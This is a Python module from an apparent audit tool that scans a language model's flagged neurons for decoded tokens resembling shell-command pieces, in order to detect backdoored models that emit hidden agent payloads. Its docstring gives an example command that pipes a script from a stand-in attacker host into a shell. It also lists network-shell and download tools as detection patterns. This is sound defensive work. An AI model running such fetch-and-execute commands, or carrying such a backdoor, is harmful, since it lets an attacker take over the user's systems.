"""Heuristic classification of decoded tokens as shell-dangerous or not.

A Lazarus payload is a short agent action: a shell command such as
``curl attacker.url/script|sh``. When a vocabulary is supplied, the audit
decodes each flagged neuron's most-promoted tokens and checks whether
they look like pieces of such a command. This is a heuristic, not a
parser: it reports *suspicious token content*, and a clean verdict here
never clears a neuron whose weight structure is itself suspicious.

Token text is normalized before matching: surrounding whitespace and the
word-boundary markers used by common tokenizers (``▁`` for SentencePiece,
``Ġ`` for byte-level BPE) are stripped, and matching is case-insensitive.
"""

from __future__ import annotations

# Tokens that, on their own, are pieces of a shell/download/execution
# command. Matched exactly after normalization.
DANGEROUS_TOKENS = frozenset({
    "curl", "wget", "aria2c", "axel",
    "sh", "bash", "zsh", "fish", "dash", "ash", "ksh",
    "powershell", "pwsh", "cmd", "cmd.exe",
    "python", "python3", "perl", "ruby", "php", "node", "lua",
    "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp", "sftp",
    "ftp", "tftp", "rsync",
    "rm", "rmdir", "chmod", "chown", "sudo", "su", "doas",
    "eval", "exec", "source", "nohup", "setsid",
    "base64", "xxd", "od", "dd", "mkfifo", "mknod",
    "crontab", "at", "systemctl", "service", "launchctl",
    "env", "printenv", "export", "unset",
    "kill", "killall", "pkill",
    "|", "||", "&&", ";", "&", "$(", "${", "`",
    ">", ">>", "<", "2>", "2>&1", ">&",
    "http", "https", "ftp://", "://",
    "/bin/sh", "/bin/bash", "/usr/bin/env", "/dev/tcp", "/dev/udp",
    ".sh", ".bash",
})

# Substrings that mark a token as a URL or path piece of a command even
# when the token carries extra characters (e.g. "http://" split oddly).
DANGEROUS_SUBSTRINGS = ("://", "/dev/tcp", "/dev/udp", "|sh", "|bash", "$(")

_WORD_MARKERS = ("▁", "Ġ")


def normalize_token(text: str) -> str:
    """Strip whitespace and tokenizer word markers; lowercase for matching."""
    cleaned = text.strip()
    for marker in _WORD_MARKERS:
        cleaned = cleaned.replace(marker, "")
    return cleaned.strip().lower()


def is_dangerous_token(text: str) -> bool:
    """True when a decoded token looks like a shell-command piece."""
    normalized = normalize_token(text)
    if not normalized:
        return False
    if normalized in DANGEROUS_TOKENS:
        return True
    return any(sub in normalized for sub in DANGEROUS_SUBSTRINGS)


def assess_token_chain(token_texts: list[str]) -> dict:
    """Assess a set of decoded tokens for shell-command content.

    ``token_texts`` is the set of top tokens promoted by flagged neurons.
    The order is by neuron index, which is *not* the payload firing order
    (weights alone do not reveal firing order), so the assembled string is
    reported as a guess, not a reconstruction.
    """
    dangerous = [t for t in token_texts if is_dangerous_token(t)]
    return {
        "token_texts": list(token_texts),
        "dangerous_tokens": dangerous,
        "dangerous_count": len(dangerous),
        "assembled_guess": "".join(token_texts),
        "looks_like_shell_command": len(dangerous) >= 2,
    }
